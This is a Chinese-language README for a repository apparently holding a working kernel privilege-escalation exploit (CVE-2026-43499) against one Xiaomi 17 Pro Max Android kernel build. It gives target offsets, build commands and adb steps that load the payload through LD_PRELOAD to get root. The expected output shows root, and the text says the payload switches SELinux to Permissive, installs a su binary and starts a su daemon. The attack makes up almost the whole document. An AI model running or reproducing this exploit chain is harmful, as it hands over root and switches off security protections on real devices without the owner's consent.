# CVE-2026-43499 For `popsicle`

该仓库包含`CVE-2026-43499`对小米17 Pro Max `popsicle` 的利用，适用于内核版本号为`6.12.23-android16-5-g75e9b1c7ae7c-abogki463945075-4k`的设备（已在`popsicle_images_OS3.0.313.0.WPBCNXM_16.0`和`popsicle_images_OS3.0.315.0.WPBCNXM_16.0`版本上测试）。

## `popsicle` Profile

```json
{
  "p0_phys_offset": "0x80000000",
  "p0_kernel_phys_load": "0xc7800000",
  "target_device_path": "/dev/uinput", 
  "direct_root_cpu": 7
}
```

前两个物理地址可以从已 Root 设备读取 `/proc/iomem` 自动推导：

```sh
python3 detect_offset.py
```

直接运行即可，脚本自动通过 `adb shell su -c` 读取第一个可用设备的内存布局，并打印两个 profile 字段。

后两个字段可以运行以下脚本获取：

```sh
python3 detect_device.py
```

## 生成 target

依赖 Python 3 和 `llvm-objdump`：

```sh
python3 generate_target.py \
  --boot boot.img \
  --profile profile.json \
  -o source/src/target.h
```

## 编译

```sh
make -C source clean preload
```

NDK 无法自动发现时：

```sh
NDK_ROOT=/path/to/android-ndk make -C source clean preload
```

产物：

```text
source/build/bin/preload.so
```

## 运行

```sh
adb push source/build/bin/preload.so /data/local/tmp/preload.so
adb shell 'chmod 0644 /data/local/tmp/preload.so'
adb shell 'LD_PRELOAD=/data/local/tmp/preload.so /system/bin/true'
adb shell '/data/local/tmp/su -c id'
```

成功时会输出：

```text
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
direct-root-summary root=1 id=1 su=1/... selinux=1->0 uid=0 euid=0 gid=0 egid=0
```

链路获得 `init_cred` 后将 SELinux 切换到 Permissive，并重新加载当前 policy。随后安装`/data/local/tmp/su`、adb mount namespace 中的 `su`，并启动当前开机周期内持续运行的 su daemon，重启后失效。

## 限制

利用完成后，新启动的 App 进程无法完成 Framework 初始化闪退。重启设备后即可恢复。
